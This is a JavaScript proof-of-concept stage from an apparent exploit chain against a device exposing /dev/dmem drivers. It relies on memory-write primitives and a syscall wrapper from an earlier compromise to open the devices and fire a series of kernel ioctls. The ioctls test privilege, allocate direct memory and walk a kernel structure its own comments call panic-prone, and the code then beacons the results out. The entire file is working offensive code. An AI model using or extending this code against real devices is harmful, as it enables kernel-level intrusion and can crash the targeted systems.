// probe218 — dmem ioctl: privilege discriminator + container-0 allocation.
//
//   round 0: open /dev/dmem0, /dev/dmem2
//   round 1: ioctl(dmem2, 0xc030801e, zeros)   -> 0x19 = no bit62, 0x16 = privileged
//            ioctl(dmem2, 0xc0288010, zeros)   -> 1 = unpriv, 2/0x16 = privileged
//            ioctl(dmem2, 0x4008800a, &u64)    -> container-4 region-0 size
//   round 2: ioctl(dmem0, 0xc0288011, {0,0,0x4000,0x4000,0})  -> DMEM address
//   round 3: ioctl(dmem0, 0xc0208016, {0,0x5000000000,0x4000,0}) -> free extent
//
// Rounds 1-2 are documented zero-side-effect.  Round 3 walks container 0's
// splay tree and is the only panic-risk step, so it runs last: the earlier
// beacons are already out if it faults.
const p218_SYS_OPEN = 5;
const p218_SYS_IOCTL = 54;
const p218_O_RDWR = 2;

globalThis.POC_ROUNDS = 4;
globalThis.POC_QUIET = false;

const p218_DMEM2_MAP = 0xc030801e;
const p218_DMEM2_ALLOC_PRIV = 0xc0288010;
const p218_QUERY_SIZE = 0x4008800a;
const p218_DMEM0_ALLOC = 0xc0288011;
const p218_FREE_EXTENT = 0xc0208016;

let p218_path0 = 0;
let p218_path2 = 0;
let p218_zero30 = 0;
let p218_zero28 = 0;
let p218_out8 = 0;
let p218_alloc = 0;
let p218_extent = 0;
let p218_fd0 = -1;
let p218_fd2 = -1;
let p218_r_map = null;
let p218_r_priv = null;
let p218_r_size = null;
let p218_r_p3 = null;
let p218_r_extent = null;

function p218_prev(index) {
  const prev = globalThis.POC_PREV;
  if (!prev || prev[index] === null || prev[index] === undefined) return null;
  const signed = BigInt.asIntN(64, prev[index]);
  if (signed < 0n || signed > BigInt(Number.MAX_SAFE_INTEGER)) return -1;
  return Number(signed);
}

function p218_u64(addr) {
  const off = addr - native_context.stage.backing;
  return BigInt(stage_view.getUint32(off, true)) | (BigInt(stage_view.getUint32(off + 4, true)) << 32n);
}

function p218_str(text) {
  const p = malloc(text.length + 1);
  for (let i = 0; i < text.length; i++) write8(p + i, text.charCodeAt(i) & 0xff);
  write8(p + text.length, 0);
  return p;
}

function p218_hex(value) {
  return value === null ? 'null' : '0x' + BigInt(value).toString(16);
}

function poc_prepare() {
  p218_path0 = p218_str('/dev/dmem0');
  p218_path2 = p218_str('/dev/dmem2');
  p218_zero30 = malloc(0x30);
  p218_zero28 = malloc(0x28);
  p218_out8 = malloc(8);
  p218_alloc = malloc(0x28);
  p218_extent = malloc(0x20);
  for (let i = 0; i < 0x30; i++) write8(p218_zero30 + i, 0);
  for (let i = 0; i < 0x28; i++) write8(p218_zero28 + i, 0);
  write64(p218_out8, 0);
  // {hint=0, limit=0, size=0x4000, align=0x4000, type=0}
  write64(p218_alloc + 0, 0);
  write64(p218_alloc + 8, 0);
  write64(p218_alloc + 16, 0x4000);
  write64(p218_alloc + 24, 0x4000);
  write64(p218_alloc + 32, 0);
  // {q0=0, q1=0x5000000000, q2=0x4000, q3=0}
  write64(p218_extent + 0, 0);
  write64(p218_extent + 8, 0x5000000000);
  write64(p218_extent + 16, 0x4000);
  write64(p218_extent + 24, 0);
  globalThis.PROBE_OUTPUTS = [];
}

function poc_run() {
  const T = native_context.targets;
  const round = globalThis.POC_ROUND;

  if (round === 0) {
    return [
      { rax: p218_SYS_OPEN, address: T.syscall_wrapper, args: [p218_path0, p218_O_RDWR], tag: 'open_dmem0' },
      { rax: p218_SYS_OPEN, address: T.syscall_wrapper, args: [p218_path2, p218_O_RDWR], tag: 'open_dmem2' },
    ];
  }

  if (round === 1) {
    p218_fd0 = p218_prev(1);
    p218_fd2 = p218_prev(2);
    const d2 = p218_fd2;
    const fd = d2 === null ? -1 : d2;
    return [
      { rax: p218_SYS_IOCTL, address: T.syscall_wrapper, args: [fd, p218_DMEM2_MAP, p218_zero30], tag: 'p1a_map' },
      { rax: p218_SYS_IOCTL, address: T.syscall_wrapper, args: [fd, p218_DMEM2_ALLOC_PRIV, p218_zero28], tag: 'p1b_alloc' },
      { rax: p218_SYS_IOCTL, address: T.syscall_wrapper, args: [fd, p218_QUERY_SIZE, p218_out8], tag: 'p2_size4' },
    ];
  }

  if (round === 2) {
    p218_r_map = p218_prev(1);
    p218_r_priv = p218_prev(2);
    p218_r_size = p218_prev(3);
    const fd = p218_fd0 === null ? -1 : p218_fd0;
    return [
      { rax: p218_SYS_IOCTL, address: T.syscall_wrapper, args: [fd, p218_DMEM0_ALLOC, p218_alloc], tag: 'p3_alloc' },
    ];
  }

  p218_r_p3 = p218_prev(1);
  const fd = p218_fd0 === null ? -1 : p218_fd0;
  return [
    { rax: p218_SYS_IOCTL, address: T.syscall_wrapper, args: [fd, p218_FREE_EXTENT, p218_extent], tag: 'p2b_extent' },
  ];
}

function poc_done() {
  return globalThis.POC_ROUND + 1 >= 4;
}

function poc_finish() {
  p218_r_extent = p218_prev(1);
  beacon(
    'P218',
    `p1a_map=${p218_r_map === null ? 'null' : p218_r_map}|p1b_alloc=${p218_r_priv === null ? 'null' : p218_r_priv}` +
      `|p2_size4=${p218_r_size === null ? 'null' : p218_r_size}|size4=0x${p218_u64(p218_out8).toString(16)}` +
      `|p3_ret=${p218_r_p3 === null ? 'null' : p218_r_p3}|p3_addr=0x${p218_u64(p218_alloc).toString(16)}` +
      `|p2b_ret=${p218_r_extent === null ? 'null' : p218_r_extent}` +
      `|p2b_start=0x${p218_u64(p218_extent).toString(16)}|p2b_len=0x${p218_u64(p218_extent + 24).toString(16)}`,
  );
}
